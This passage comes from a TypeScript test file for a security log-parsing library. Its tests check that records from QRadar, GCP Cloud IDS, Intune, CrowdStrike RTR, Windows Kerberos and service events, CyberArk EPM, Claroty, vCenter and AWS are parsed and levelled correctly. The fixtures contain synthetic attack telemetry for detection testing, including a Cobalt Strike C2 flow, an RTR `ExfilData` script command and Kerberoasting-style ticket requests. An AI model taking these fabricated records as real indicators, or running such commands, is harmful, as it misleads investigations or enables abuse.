    ok(!!String(r?.[f] ?? "").trim(), `3r: …and ${f} is populated from SentinelOne's own camelCase name (got ${r?.[f]})`);
  }
}


// ── 3s. No level map may emit a value outside the schema ───────────────────
// `level` is error|warn|info|debug. Anything else sails through to storage,
// where every severity filter and threshold comparison silently fails to match
// it — the record is stored but invisible to the alerting that should have seen
// it first. Two maps emitted "critical": Cisco IOS syslog severities 0-2 and
// ServiceNow priority 1, i.e. exactly the most severe records in each.
{
  // Uses the module-level `src` (barrel + all pack files) — the level maps
  // this scans live in the parser packs since the mechanical split.
  const LEGAL = new Set(["error", "warn", "info", "debug"]);
  const offenders: string[] = [];
  const srcLines = src.split("\n");
  let cur = "?";
  for (let i = 0; i < srcLines.length; i++) {
    const fm = srcLines[i].match(/^(?:export\s+)?function\s+(\w+)/);
    if (fm) cur = fm[1];
    // Only maps that actually feed a `level:` field within the next few lines.
    if (!/\b(sevMap|numMap|levelMap|lvlMap|severityMap)\b\s*:/.test(srcLines[i])) continue;
    const feedsLevel = srcLines.slice(i, i + 14).some(l => /level:\s*\w*(sevMap|numMap|levelMap|lvlMap|severityMap)\b/.test(l));
    if (!feedsLevel) continue;
    const vals = [...srcLines[i].matchAll(/"(\w[\w-]*)"\s*(?:,|\})/g)].map(m => m[1]);
    const illegal = [...new Set(vals.filter(v => !LEGAL.has(v) && !/^\d+$/.test(v)))];
    if (illegal.length) offenders.push(`${cur} L${i + 1} -> ${illegal.join(",")}`);
  }
  ok(offenders.length === 0,
    `3s: every level map emits only error|warn|info|debug (${offenders.length} offender(s): ${offenders.slice(0, 4).join(" | ")})`);

  // Behavioural: the two records that used to come out "critical".
  const snow: any = parseLogLine(JSON.stringify({ event: "IncidentCreated", number: "INC0012345",
    priority: "1", category: "Security", opened_by: "jrivera", assignment_group: "SOC",
    short_description: "Malware detected", sys_created_on: "2026-08-08 09:14:02" }));
  ok(LEGAL.has(String(snow?.level)),
    `3s: a ServiceNow priority-1 incident has a legal level (got ${snow?.level})`);
}


// ── 3u. A QRadar offence carries a verdict and a disposition ───────────────
// Two QRadar parsers exist and the first one in the chain wins every record
// that has an `id` and a magnitude, which is every record the /siem/offenses
// API actually returns. That winner emitted no `action` at all — the field 225
// shipped rule predicates key on — and dropped `status`, so an offence a human
// had already investigated and CLOSED in QRadar arrived byte-identical to a
// live one. The analyst re-works a case that was already settled.
{
  const offense = (over: any) => JSON.stringify({
    id: 8801, description: "Excessive Firewall Denies\n", offense_type: 7,
    offense_source: "10.14.2.55", magnitude: 7, severity: 8, credibility: 6,
    relevance: 5, status: "OPEN", start_time: 1754640842000, categories: ["Firewall Deny"],
    event_count: 1842, flow_count: 0, source_network: "Net-10-14-2",
    assigned_to: "jrivera", inactive: false, ...over,
  });

  const live: any = parseLogLine(offense({}));
  ok(live?.source === "qradar", `3u: a QRadar offence routes to qradar (got ${live?.source})`);
  // REVERSED, deliberately. An earlier round made this parser derive a verdict
  // from the offence MAGNITUDE so the record would have something in `action`.
  // That asserts an enforcement QRadar never made — the product correlates, it
  // does not permit or refuse — and it filed every CLOSED offence as "allow",
  // which reads as "this was permitted". The stated justification was that
  // shipped rules key on `action`; the library's one QRadar rule keys on
  // `message`, so nothing shipped depended on it. The disposition belongs in a
  // field, which the assertions below already require.
  ok(live?.action === undefined || live?.action === null || live?.action === "",
    `3u: an offence carries no derived verdict — QRadar enforces nothing (action=${live?.action})`);
  ok(live?.fields?.offenseStatus === "OPEN",
    `3u: the offence disposition survives (got ${JSON.stringify(live?.fields?.offenseStatus)})`);
  ok(live?.fields?.eventCount === "1842",
    `3u: the offence's event count survives (got ${live?.fields?.eventCount})`);
  ok(live?.fields?.assignedTo === "jrivera",
    `3u: the assignee survives so the case can be routed (got ${live?.fields?.assignedTo})`);
  ok(!/\n/.test(String(live?.message ?? "")),
    "3u: QRadar's trailing newline in `description` does not land mid-message");

  // The one that matters: closed is not live.
  const settled: any = parseLogLine(offense({
    status: "CLOSED", close_time: 1754650000000, closing_reason_id: 2, closing_user: "mchen",
  }));
  ok(settled?.fields?.offenseStatus === "CLOSED",
    `3u: a closed offence says so (got ${JSON.stringify(settled?.fields?.offenseStatus)})`);
  // The distinction that actually matters — a settled case must not read like a
  // live one — is carried by the disposition FIELD, not by a verdict. Asserting
  // it here rather than on `action` is the whole point of the reversal above.
  ok(String(settled?.fields?.offenseStatus) !== String(live?.fields?.offenseStatus),
    `3u: a CLOSED offence does not read like a live one ` +
    `(closed=${settled?.fields?.offenseStatus}, open=${live?.fields?.offenseStatus})`);
}


// ── 3v. GCP service parsers are not eaten by the generic audit reader ──────
// Every GCP service ships through one Cloud Logging envelope, and the generic
// audit-log reader sits ~44k lines ahead of the parsers written for individual
// services — so each of those parsers was dead for its own vendor's traffic,
// the same structural shadowing already found in the Azure family.
// The Cloud IDS case is the one that hurts: a CRITICAL Cobalt Strike C2
// detection, carrying both endpoints, the port and the protocol, arrived with
// message = the URL-encoded log name and NO addresses at all. Nothing a network
// rule keys on survived. It also only ever read a bare `finding`, never the
// jsonPayload envelope GCP actually delivers.
{
  const idsThreat = JSON.stringify({
    insertId: "idsx1",
    jsonPayload: { finding: {
      name: "projects/acme-prod/locations/us-central1/endpoints/ids-ep-1/threats/9931",
      category: "command-and-control", severity: "CRITICAL", threatId: "86213",
      createTime: "2026-08-09T15:02:11.310Z",
      networkInfo: { clientIp: "10.42.7.19", serverIp: "185.220.101.44", protocol: "TCP",
        destinationPort: 8443, sourcePort: 51122, direction: "CLIENT_TO_SERVER" },
      details: "Cobalt Strike Beacon C2 traffic" } },
    resource: { type: "ids.googleapis.com/Endpoint", labels: { project_id: "acme-prod", location: "us-central1" } },
    timestamp: "2026-08-09T15:02:11.400Z", severity: "CRITICAL",
    logName: "projects/acme-prod/logs/ids.googleapis.com%2Fthreat",
    receiveTimestamp: "2026-08-09T15:02:12.001Z",
  });
  const ids: any = parseLogLine(idsThreat);
  ok(ids?.source === "google-cloud-ids",
    `3v: a Cloud IDS threat routes to Cloud IDS, not the generic reader (got ${ids?.source})`);
  ok(ids?.sourceIp === "10.42.7.19" && ids?.destinationIp === "185.220.101.44",
    `3v: both endpoints of the C2 flow survive (src=${ids?.sourceIp} dst=${ids?.destinationIp})`);
  ok(ids?.port === 8443, `3v: the destination port survives (got ${ids?.port})`);
  ok(/command-and-control/i.test(String(ids?.message)),
    `3v: the threat category is in the message, not the log name (got ${String(ids?.message).slice(0, 80)})`);
  ok(ids?.level === "error", `3v: a CRITICAL C2 detection is an error (got ${ids?.level})`);

  const registry: any = parseLogLine(JSON.stringify({
    protoPayload: {
      "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      authenticationInfo: { principalEmail: "ci-deployer@acme-prod.iam.gserviceaccount.com" },
      requestMetadata: { callerIp: "34.72.11.9", callerSuppliedUserAgent: "google-cloud-sdk gcloud/458.0.1" },
      serviceName: "artifactregistry.googleapis.com",
      methodName: "google.devtools.artifactregistry.v1.ArtifactRegistry.DeletePackage",
      authorizationInfo: [{ permission: "artifactregistry.packages.delete", granted: true }],
      resourceName: "projects/acme-prod/locations/us-central1/repositories/containers/packages/api-gateway",
    },
    resource: { type: "audited_resource", labels: { project_id: "acme-prod" } },
    timestamp: "2026-08-09T14:22:31.482Z", severity: "NOTICE",
    logName: "projects/acme-prod/logs/cloudaudit.googleapis.com%2Factivity",
  }));
  ok(registry?.source === "gcp-artifact-registry",
    `3v: an Artifact Registry audit event routes to its own parser (got ${registry?.source})`);
  ok(/api-gateway/.test(String(registry?.message)),
    "3v: WHICH package was deleted survives — two deletions must not read alike");
  ok(registry?.level === "warn",
    `3v: deleting a published package is not routine info (got ${registry?.level})`);

  const beyondcorp: any = parseLogLine(JSON.stringify({
    protoPayload: {
      "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      authenticationInfo: { principalEmail: "dpatel@acme.com" },
      requestMetadata: { callerIp: "203.0.113.77", callerSuppliedUserAgent: "Mozilla/5.0" },
      serviceName: "beyondcorp.googleapis.com",
      methodName: "google.cloud.beyondcorp.appconnections.v1.AppConnectionsService.DeleteAppConnection",
      resourceName: "projects/acme-prod/locations/us-central1/appConnections/hr-portal",
      authorizationInfo: [{ permission: "beyondcorp.appConnections.delete", granted: true }],
    },
    resource: { type: "audited_resource", labels: { project_id: "acme-prod" } },
    timestamp: "2026-08-09T16:10:04.220Z", severity: "NOTICE",
    logName: "projects/acme-prod/logs/cloudaudit.googleapis.com%2Factivity",
  }));
  ok(beyondcorp?.source === "gcp-beyondcorp",
    `3v: a BeyondCorp audit event routes to its own parser (got ${beyondcorp?.source})`);
  ok(/hr-portal/.test(String(beyondcorp?.message)),
    "3v: WHICH zero-trust connection was torn down survives");

  // The deferral must not swallow ordinary audit traffic.
  const plain: any = parseLogLine(JSON.stringify({
    protoPayload: {
      "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
      authenticationInfo: { principalEmail: "kwong@acme.com" },
      requestMetadata: { callerIp: "198.51.100.23" },
      serviceName: "storage.googleapis.com", methodName: "storage.buckets.delete",
      resourceName: "projects/_/buckets/acme-backups",
    },
    resource: { type: "gcs_bucket", labels: { bucket_name: "acme-backups" } },
    timestamp: "2026-08-09T17:00:00.000Z", severity: "NOTICE",
    logName: "projects/acme-prod/logs/cloudaudit.googleapis.com%2Factivity",
  }));
  ok(plain?.parserUsed === "gcp",
    `3v: a plain GCS audit event still belongs to the generic reader (got ${plain?.parserUsed})`);
}


// ── 3w. MDM records reach the vendor that produced them ───────────────────
// The MDM gates were all universal — `id` + `operatingSystem` + `complianceState`
// for Ivanti, a bare `serialNumber` for Jamf — so whichever ran first claimed
// every MDM record on the wire. A Dell Windows laptop enrolled in Microsoft
// Intune was reported first as Ivanti EPMM and then as Jamf: two products that
// could not have produced it (Jamf manages Apple estates), with the device name
// replaced by a GUID and no user at all.
{
  const managedDevice = JSON.stringify({
    id: "a1b2c3d4", deviceName: "LAPTOP-4471", managedDeviceOwnerType: "company",
    complianceState: "noncompliant", operatingSystem: "Windows", osVersion: "10.0.19045.4046",
    userPrincipalName: "jrivera@acme.com", emailAddress: "jrivera@acme.com",
    lastSyncDateTime: "2026-08-09T11:58:02Z", enrolledDateTime: "2025-03-04T09:12:00Z",
    jailBroken: "Unknown", managementAgent: "mdm", azureADRegistered: true,
    deviceEnrollmentType: "windowsAzureADJoin", serialNumber: "5CD1234ABC",
    model: "Latitude 7440", manufacturer: "Dell Inc.",
  });
  const dev: any = parseLogLine(managedDevice);
  ok(dev?.source === "microsoft-intune",
    `3w: a Windows Intune device is not some other vendor's MDM record (got ${dev?.source})`);
  ok(dev?.hostname === "LAPTOP-4471",
    `3w: the device NAME survives, not the enrolment GUID (got ${dev?.hostname})`);
  ok(dev?.user === "jrivera@acme.com",
    `3w: the device's user survives (got ${dev?.user})`);
  ok(dev?.level === "warn",
    `3w: a noncompliant device is not routine info (got ${dev?.level})`);

  // A remote wipe: destructive, admin-initiated, and it used to fall all the way
  // through to the generic JSON reader — no user, no host, no verdict, the whole
  // record as the message and Microsoft's componentName leaking in as category.
  const wipe: any = parseLogLine(JSON.stringify({
    id: "c5c8a2f1-0f3e-4c1e-9d2a-77f0b1a2c3d4", displayName: "Wipe", componentName: "Enrollment",
    actor: { type: "admin", auditActorType: "ItPro", applicationDisplayName: "Microsoft Intune Portal",
      userPrincipalName: "admin@acme.com", ipAddress: "203.0.113.44", userId: "9f2b1d" },
    activity: "Wipe ManagedDevice", activityDateTime: "2026-08-09T12:04:11.123Z",
    activityType: "Action", activityOperationType: "Set", activityResult: "Success",
    resources: [{ displayName: "LAPTOP-4471", modifiedProperties: [], type: "ManagedDevice", resourceId: "a1b2c3" }],
    category: "Enrollment",
  }));
  ok(wipe?.source === "microsoft-intune",
    `3w: a remote wipe is attributed to Intune, not the generic JSON reader (got ${wipe?.source})`);
  ok(wipe?.user === "admin@acme.com",
    `3w: the admin who ordered the wipe is named (got ${wipe?.user})`);
  ok(wipe?.hostname === "LAPTOP-4471",
    `3w: the device that got wiped is named (got ${wipe?.hostname})`);
  ok(/wipe/i.test(String(wipe?.message)),
    `3w: the message says a wipe happened (got ${String(wipe?.message).slice(0, 70)})`);
  ok(wipe?.level === "warn",
    `3w: destroying a managed endpoint is not routine info (got ${wipe?.level})`);
  ok(wipe?.category === "endpoint",
    `3w: Microsoft's componentName does not leak in as the category (got ${wipe?.category})`);
  ok(wipe?.action != null, `3w: the wipe carries a verdict (got ${wipe?.action})`);

  // …and the widened Intune gate must not become the over-broad one it displaced.
  const notIntune: any = parseLogLine(JSON.stringify({
    displayName: "Quarterly Revenue", id: "rpt-88", owner: "finance", rows: 4120,
  }));
  ok(notIntune?.source !== "microsoft-intune",
    `3w: a bare displayName+id is not an Intune audit event (got ${notIntune?.source})`);
}

// ── 3x. An RTR record says what was typed on the host ─────────────────────
// Real Time Response is an operator running commands on a production endpoint.
// The command itself was dropped, so `runscript -CloudFile='CollectMemory'` and
// `runscript -CloudFile='ExfilData'` arrived as the same record — the one field
// separating incident response from an insider abusing the IR tool. No `action`
// either, so no outcome filter could tell a refused command from one that ran.
{
  const rtr = (over: any) => JSON.stringify({
    event_type: "RTRSessionStart", SessionId: "8f2c1d9a-4e5b-4c11-a1f2-9b3d5e7a0c11",
    CommandName: "runscript", OperatorName: "kwong@acme.com", HostName: "WIN-SRV-DC02",
    aid: "3f9b2c", cid: "a7d1e", Status: "success",
    CommandString: "runscript -CloudFile='CollectMemory' -CommandLine=''",
    timestamp: "2026-08-09T13:41:02Z", OfflineQueued: false, ...over,
  });
  const ok1: any = parseLogLine(rtr({}));
  ok(ok1?.source === "crowdstrike-rtr", `3x: an RTR record routes to RTR (got ${ok1?.source})`);
  ok(/CollectMemory/.test(String(ok1?.message)) || /CollectMemory/.test(String(ok1?.fields?.commandLine)),
    "3x: the command the operator typed survives");
  ok(ok1?.action != null, `3x: an RTR command carries a verdict (got ${ok1?.action})`);

  const refused: any = parseLogLine(rtr({ Status: "failed", CommandString: "runscript -CloudFile='ExfilData'" }));
  ok(String(refused?.message) !== String(ok1?.message),
    "3x: two different commands do not produce the same record");
  ok(refused?.level === "error" && ok1?.level !== "error",
    `3x: a failed command outranks a successful one (failed=${refused?.level} ok=${ok1?.level})`);
}

// ── 3y. ThousandEyes matched none of its own vendor's field names ─────────
// The gate demanded bare `test` and `type` plus snake_case vendor markers, while
// the API is camelCase throughout (`testName`, `testId`, `metricsType`,
// `accountGroupName`) — the sibling parseThousandEyes gates on exactly those. Two
// parsers for one vendor disagreed about the vendor's own field names, and this
// one matched nothing that arrives: an 18.5%-loss test with a refused connection
// fell through to the generic JSON reader.
{
  const te: any = parseLogLine(JSON.stringify({
    testName: "HQ to Salesforce", testId: 4487211, agentName: "London-3", agentId: 112,
    roundId: 1786104900, metricsType: "http-server", loss: 18.5, latency: 242,
    errorType: "Connect", errorDetail: "Connection refused", responseCode: 0,
    serverIp: "203.0.113.9", accountGroupName: "Acme Prod", date: "2026-08-09 14:15:00",
  }));
  ok(te?.source === "cisco-thousandeyes",
    `3y: a ThousandEyes test result routes to ThousandEyes (got ${te?.source})`);
  ok(/HQ to Salesforce/.test(String(te?.message)),
    `3y: WHICH test failed survives (got ${String(te?.message).slice(0, 70)})`);
  ok(/Connect/.test(String(te?.message)),
    "3y: the reachability error survives, not just the loss percentage");
  ok(te?.level === "error",
    `3y: a refused connection is an error whatever the loss number says (got ${te?.level})`);
}


// ── 3z. A critical code-scanning finding is not a warning ─────────────────
// CodeQL emits two severities that answer different questions: `rule.severity`
// is the ANALYSIS level (error | warning | note — linter vocabulary) and
// `rule.security_severity_level` is the security rating (critical | high | …).
// The parser read the analysis level first, so a CRITICAL SQL injection reported
// "[ERROR]" — not a key in the severity map at all — and fell through to the
// open-alert default of `warn`. It also dropped the file and line, so every
// alert on a repository read identically and none of them was actionable.
{
  const ghas = (over: any) => JSON.stringify({
    action: "created",
    alert: {
      number: 42, created_at: "2026-08-09T10:00:00Z", state: "open",
      rule: { id: "js/sql-injection", severity: "error", security_severity_level: "critical",
        name: "js/sql-injection", tags: ["security", "external/cwe/cwe-089"] },
      tool: { name: "CodeQL", version: "2.16.1" },
      most_recent_instance: { ref: "refs/heads/main", state: "open", commit_sha: "9f2b1d",
        location: { path: "src/db/queries.js", start_line: 88, end_line: 88 } },
      ...over,
    },
    repository: { id: 771, name: "payments-api", full_name: "acme/payments-api", private: true },
    sender: { login: "dependabot[bot]", type: "Bot" },
  });
  const crit: any = parseLogLine(ghas({}));
  ok(crit?.source === "github-advanced-security",
    `3z: a code-scanning webhook routes to GHAS (got ${crit?.source})`);
  ok(crit?.level === "error",
    `3z: a CRITICAL SQL-injection finding is an error, not a warning (got ${crit?.level})`);
  ok(/CRITICAL/.test(String(crit?.message)),
    `3z: the SECURITY severity is reported, not the linter level (got ${String(crit?.message).slice(0, 80)})`);
  ok(/queries\.js/.test(String(crit?.message)) || /queries\.js/.test(String(crit?.fields?.findingLocation)),
    "3z: WHERE the vulnerability is survives — a finding you cannot locate is not actionable");
  ok(/CWE-089/i.test(String(crit?.message)) || /CWE-089/i.test(String(crit?.fields?.cwe ?? "")),
    "3z: the CWE survives so the finding joins everything else about that weakness class");

  // A low-severity note must not be promoted by the same change.
  const note: any = parseLogLine(ghas({
    rule: { id: "js/unused-local", severity: "note", security_severity_level: "low", tags: ["maintainability"] },
  }));
  ok(note?.level === "info",
    `3z: a low-severity note stays info (got ${note?.level})`);
}

// ── 3aa. GitHub's bot principals survive edge normalisation ───────────────
// `user` is a GROUPING entity, and edge-stripping exists so `bob` and `bob)` do
// not split a threshold window. But GitHub principals are literally
// `dependabot[bot]` / `github-actions[bot]` / `renovate[bot]`, so blindly
// removing the trailing bracket produced `dependabot[bot` — a different key from
// the one every other system uses, reintroducing the exact split the
// normalisation exists to prevent. A closer that BALANCES an opener inside the
// value is part of the name.
{
  const bot: any = parseLogLine(JSON.stringify({
    action: "created",
    alert: { number: 7, state: "open", created_at: "2026-08-09T10:00:00Z",
      rule: { id: "js/xss", security_severity_level: "high" }, tool: { name: "CodeQL" } },
    repository: { full_name: "acme/web" }, sender: { login: "github-actions[bot]" },
  }));
  ok(bot?.user === "github-actions[bot]",
    `3aa: a GitHub bot principal keeps its closing bracket (got ${JSON.stringify(bot?.user)})`);

  // …and the original defect this normalisation was written for still holds.
  const trailing: any = parseLogLine("2026-08-09T10:00:00Z host sshd[1234]: Accepted password for user svc_backup) from 10.0.0.5 port 22");
  ok(trailing?.user !== "svc_backup)",
    `3aa: an unbalanced trailing paren is still stripped (got ${JSON.stringify(trailing?.user)})`);
}

// ── 3ab. A boot-persistent service is not a demand-start one ──────────────
// 7045 puts the service type in param3 and the START type in param4. The start
// type was dropped, so a service that survives reboot read identically to one
// that runs once — the difference between persistence and a one-off. Worse,
// `ServiceType` was a fallback for the FILE, so a record with a type and no
// image path rendered "file=user mode service": a service type sitting in the
// field an analyst reads as the binary on disk.
{
  const svc: any = parseLogLine(JSON.stringify({
    EventID: 7045, Computer: "WIN-SRV-DC02", TimeCreated: "2026-08-09T13:02:44Z",
    Channel: "System", Provider: "Service Control Manager",
    param1: "UpdateSvc", param2: "C:\\Users\\Public\\svc.exe",
    param3: "user mode service", param4: "auto start", SubjectUserName: "SYSTEM",
  }));
  ok(/svc\.exe/.test(String(svc?.message)),
    `3ab: the service binary survives (got ${String(svc?.message).slice(0, 90)})`);
  ok(/auto start/i.test(String(svc?.message)) || /auto start/i.test(String(svc?.fields?.serviceStartType ?? "")),
    "3ab: the start type survives — persistence is the whole point of a 7045");
  ok(!/file=user mode service/.test(String(svc?.message)),
    "3ab: a service TYPE never lands in the field that names the binary on disk");

  const typeOnly: any = parseLogLine(JSON.stringify({
    EventID: 4697, Computer: "WIN-SRV-DC02", ServiceName: "UpdateSvc",
    ServiceType: "user mode service", SubjectUserName: "SYSTEM",
    TimeCreated: "2026-08-09T13:02:44Z",
  }));
  ok(!/file=/.test(String(typeOnly?.message)),
    `3ab: with no image path, no file is claimed at all (got ${String(typeOnly?.message).slice(0, 90)})`);
}


// ── 3ac. A decimal encryption type must not discard the record ────────────
// Shippers write TicketEncryptionType three ways: hex string ("0x17"), decimal
// number (23), decimal string ("23"). `.toLowerCase()` on the NUMBER threw, and
// the throw did not merely lose a field — it discarded the whole record to
// `raw`. A 4769 TGS request for a service account with RC4 IS what Kerberoasting
// looks like, so any estate whose exporter writes decimals lost the evidence for
// the detection outright, silently.
{
  const krb = (enc: any, status: any) => JSON.stringify({
    EventID: 4769, Computer: "DC01.acme.local", EventTime: "2026-08-09T09:11:02Z",
    event_data: { TargetUserName: "svc_sql@ACME.LOCAL", ServiceName: "MSSQLSvc/db01.acme.local",
      IpAddress: "10.4.2.19", TicketEncryptionType: enc, Status: status, TicketOptions: "0x40810000" },
  });
  const hex: any = parseLogLine(krb("0x17", "0x0"));
  const dec: any = parseLogLine(krb(23, 0));
  ok(hex?.parserUsed === "parseWindowsKerberosJson",
    `3ac: the hex spelling parses (got ${hex?.parserUsed})`);
  ok(dec?.parserUsed === "parseWindowsKerberosJson",
    `3ac: a DECIMAL encryption type does not discard the record (got ${dec?.parserUsed})`);
  ok(dec?.user === "svc_sql@ACME.LOCAL",
    `3ac: the requesting account survives — Kerberoasting is a per-account behaviour (got ${dec?.user})`);
  ok(/0x17/.test(String(dec?.message)),
    `3ac: decimal 23 is reported as 0x17, the spelling every Sigma rule matches (got ${String(dec?.message).slice(0, 110)})`);
  ok(dec?.action === hex?.action,
    `3ac: the two spellings of one event agree on the verdict (dec=${dec?.action} hex=${hex?.action})`);

  const failed: any = parseLogLine(JSON.stringify({
    EventID: 4771, Computer: "DC01.acme.local", EventTime: "2026-08-09T09:12:00Z",
    event_data: { TargetUserName: "jrivera", ServiceName: "krbtgt/ACME.LOCAL",
      IpAddress: "203.0.113.9", TicketEncryptionType: "0x18", Status: "0x18", PreAuthType: "0" },
  }));
  ok(failed?.action != null && String(failed.action) !== String(hex?.action),
    `3ac: a refused pre-auth does not present the same verdict as a granted ticket ` +
    `(failed=${failed?.action} granted=${hex?.action})`);
}

// ── 3ad. A blocked elevation is not routine info ──────────────────────────
// The verdict is not in `event`. `event` names the request ("Elevation
// Request"); whether EPM allowed or refused it lives in `action` / `result`.
// Testing only `event` meant a BLOCKED elevation of an executable out of a
// Downloads folder scored `info` and carried no `action` at all — invisible to
// every outcome filter, which is the one question anyone asks of a
// privilege-management product.
{
  const epm = (over: any) => JSON.stringify({
    event: "Elevation Request", eventType: "ElevationRequest",
    app: "C:\\Users\\jrivera\\Downloads\\setup.exe", application: "setup.exe",
    user: "ACME\\jrivera", policy: "Developer Elevation", machine: "WIN-WKS-0442",
    agent_id: "EPM-3f9b2c", action: "Denied", result: "Blocked",
    reason: "Application not in allowlist", publisher: "Unknown",
    hash: "a3f1b2c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2",
    timestamp: "2026-08-09T15:22:04Z", ...over,
  });
  const denied: any = parseLogLine(epm({}));
  ok(denied?.source === "cyberark-epm", `3ad: an EPM record routes to EPM (got ${denied?.source})`);
  ok(denied?.action != null && /deny|block/i.test(String(denied.action)),
    `3ad: a refused elevation reads as a denial (got ${denied?.action})`);
  ok(denied?.level === "warn",
    `3ad: a blocked elevation is not routine info (got ${denied?.level})`);
  ok(String(denied?.fields?.fileHash ?? "").startsWith("a3f1b2c4"),
    "3ad: the binary's hash survives so a blocked file can be pivoted against threat intel");
  ok(/allowlist/i.test(String(denied?.message)) || /allowlist/i.test(String(denied?.fields?.epmReason ?? "")),
    "3ad: WHY it was refused survives");

  const allowed: any = parseLogLine(epm({ action: "Allowed", result: "Elevated", reason: "" }));
  ok(String(allowed?.action) !== String(denied?.action),
    `3ad: an allowed elevation does not present the denial's verdict ` +
    `(allowed=${allowed?.action} denied=${denied?.action})`);
}

// ── 3ae. An OT alert names both ends ──────────────────────────────────────
// An OT alert is about one asset reaching another — an engineering workstation
// writing to a PLC, an HMI issuing a stop. Only the SOURCE side was kept, so
// "Unauthorized PLC Write" named who did it and never what they did it to: the
// controller that actually moves the plant.
{
  const ot: any = parseLogLine(JSON.stringify({
    AlertType: "Unauthorized PLC Write", asset: "PLC-LINE3-A", ip: "192.168.100.51",
    zone: "Production Cell 3", protocol: "Modbus", severity: "critical",
    session_id: "s-8812", timestamp: "2026-08-09T11:04:00Z",
    destination_asset: "HMI-LINE3", dst_ip: "192.168.100.10",
    category: "Unauthorized Activity", site: "Plant-A",
  }));
  ok(ot?.source === "claroty", `3ae: a Claroty alert routes to Claroty (got ${ot?.source})`);
  ok(ot?.destinationIp === "192.168.100.10",
    `3ae: the other end of the OT conversation survives (got ${ot?.destinationIp})`);
  ok(/HMI-LINE3/.test(String(ot?.message)) || ot?.fields?.otTargetAsset === "HMI-LINE3",
    "3ae: the TARGET asset is named, not just the source");
  ok(ot?.protocol === "modbus",
    `3ae: the industrial protocol lands in its own field (got ${ot?.protocol})`);
  ok(ot?.level === "error",
    `3ae: a critical unauthorized PLC write is an error (got ${ot?.level})`);
}


// ── 3af. vCenter nests its managed objects; reading them raw loses the host ─
// vCenter's event API hands you `{ name, <moref> }`, never a bare string. Read
// raw, the message rendered "host=[object Object] dc=[object Object]" and an
// OBJECT landed in `hostname`, so the ESXi host a login was aimed at could not
// be read or grouped on. Worse, vCenter does not spell failure "LoginFail" — a
// refused logon is BadUsernameSessionEvent — so a failed root login from an
// external address was filed as `info` with no source IP at all, leaving the
// brute-force threshold rule with no group key to accumulate against.
{
  const evt = (over: any) => JSON.stringify({
    eventType: "vim.event.BadUsernameSessionEvent", key: 88211,
    createdTime: "2026-08-09T19:22:04Z", userName: "root", ipAddress: "203.0.113.77",
    host: { name: "esxi-04.acme.local" }, datacenter: { name: "DC-East" },
    fullFormattedMessage: "Cannot login root@203.0.113.77", severity: "error", ...over,
  });
  const fail: any = parseLogLine(evt({}));
  ok(fail?.source === "vsphere", `3af: a vCenter event routes to vSphere (got ${fail?.source})`);
  ok(fail?.hostname === "esxi-04.acme.local",
    `3af: the ESXi host is a name, not an object (got ${JSON.stringify(fail?.hostname)})`);
  ok(!/\[object Object\]/.test(String(fail?.message)),
    `3af: no managed object stringifies into the message (got ${String(fail?.message).slice(0, 90)})`);
  ok(fail?.sourceIp === "203.0.113.77",
    `3af: the origin of the failed login survives (got ${fail?.sourceIp})`);
  ok(fail?.level === "error",
    `3af: a refused root login is not routine info (got ${fail?.level})`);
  ok(fail?.action != null && /deny|block/i.test(String(fail.action)),
    `3af: the refusal carries a verdict (got ${fail?.action})`);

  const okLogin: any = parseLogLine(evt({
    eventType: "vim.event.UserLoginSessionEvent", severity: "info",
    fullFormattedMessage: "User root@203.0.113.77 logged in",
  }));
  ok(okLogin?.level !== "error",
    `3af: a successful login is not an error (got ${okLogin?.level})`);
  ok(String(okLogin?.action) !== String(fail?.action),
    `3af: success and failure do not present the same verdict (ok=${okLogin?.action} fail=${fail?.action})`);
}

// ── 3ag. AWS stubs gated on names AWS never emits ─────────────────────────
// Two parsers demanded `vpc_lattice_event` / `product: "VPCLattice"` and the
// snake_case `enclave_cid`. AWS writes neither, so both were dead for every real
// record and their traffic fell to the generic JSON reader at `info` with the
// whole record as the message. The Lattice case is a service mesh REFUSING one
// service's call to another — `authDeniedReason` is the entire point of the log.
{
  const lattice: any = parseLogLine(JSON.stringify({
    startTime: "2026-08-09T16:04:11Z", hostHeader: "orders.acme.internal",
    serviceNetworkArn: "arn:aws:vpc-lattice:us-east-1:111122223333:servicenetwork/sn-0a1b2c",
    serviceArn: "arn:aws:vpc-lattice:us-east-1:111122223333:service/svc-9f8e7d",
    targetGroupArn: "arn:aws:vpc-lattice:us-east-1:111122223333:targetgroup/tg-4c5d",
    sourceIpPort: "10.0.1.5:52344", destinationIpPort: "10.0.2.9:443",
    requestMethod: "POST", requestPath: "/api/v1/orders", protocol: "HTTP/1.1",
    responseCode: 403, userAgent: "python-requests/2.31.0",
    authDeniedReason: "AUTH_POLICY_DENIED", bytesReceived: 812, bytesSent: 142,
  }));
  ok(lattice?.source === "AWSVPCLattice",
    `3ag: a VPC Lattice access log routes to Lattice (got ${lattice?.source})`);
  ok(lattice?.sourceIp === "10.0.1.5" && lattice?.destinationIp === "10.0.2.9",
    `3ag: the ip:port pairs are split into endpoints (src=${lattice?.sourceIp} dst=${lattice?.destinationIp})`);
  ok(lattice?.port === 443, `3ag: the destination port survives (got ${lattice?.port})`);
  ok(lattice?.action != null && /deny|block/i.test(String(lattice.action)),
    `3ag: a policy-denied mesh call reads as a denial (got ${lattice?.action})`);
  ok(/AUTH_POLICY_DENIED/.test(String(lattice?.message)) || lattice?.fields?.authDeniedReason === "AUTH_POLICY_DENIED",
    "3ag: WHY the mesh refused the call survives");
  ok(lattice?.level === "error", `3ag: a refused service-to-service call is an error (got ${lattice?.level})`);

  const enclave: any = parseLogLine(JSON.stringify({
    EnclaveID: "i-0abc123-enc18f9c2d3e4f5a6b", EnclaveCID: 16, EnclaveName: "kms-proxy",
    State: "TERMINATED", Flags: "NONE", ProcessID: 4471, MemoryMiB: 2048, CPUCount: 2,
    timestamp: "2026-08-09T18:00:00Z", reason: "AttestationFailed",
  }));
  ok(enclave?.source === "AwsNitroEnclaves",
    `3ag: nitro-cli's PascalCase enclave record is claimed (got ${enclave?.source})`);
  ok(/AttestationFailed/.test(String(enclave?.message)),
    `3ag: the attestation failure is the message, not the raw record (got ${String(enclave?.message).slice(0, 80)})`);
  ok(enclave?.level === "error",
    `3ag: a failed enclave attestation is an error (got ${enclave?.level})`);
}

// ── 3ah. Removing a guardrail is not an `info` event ──────────────────────
// CT_EVASION exists because audit-tampering verbs SUCCEED — they carry no
// errorCode, so the isError path filed them at "info". Deleting a permissions
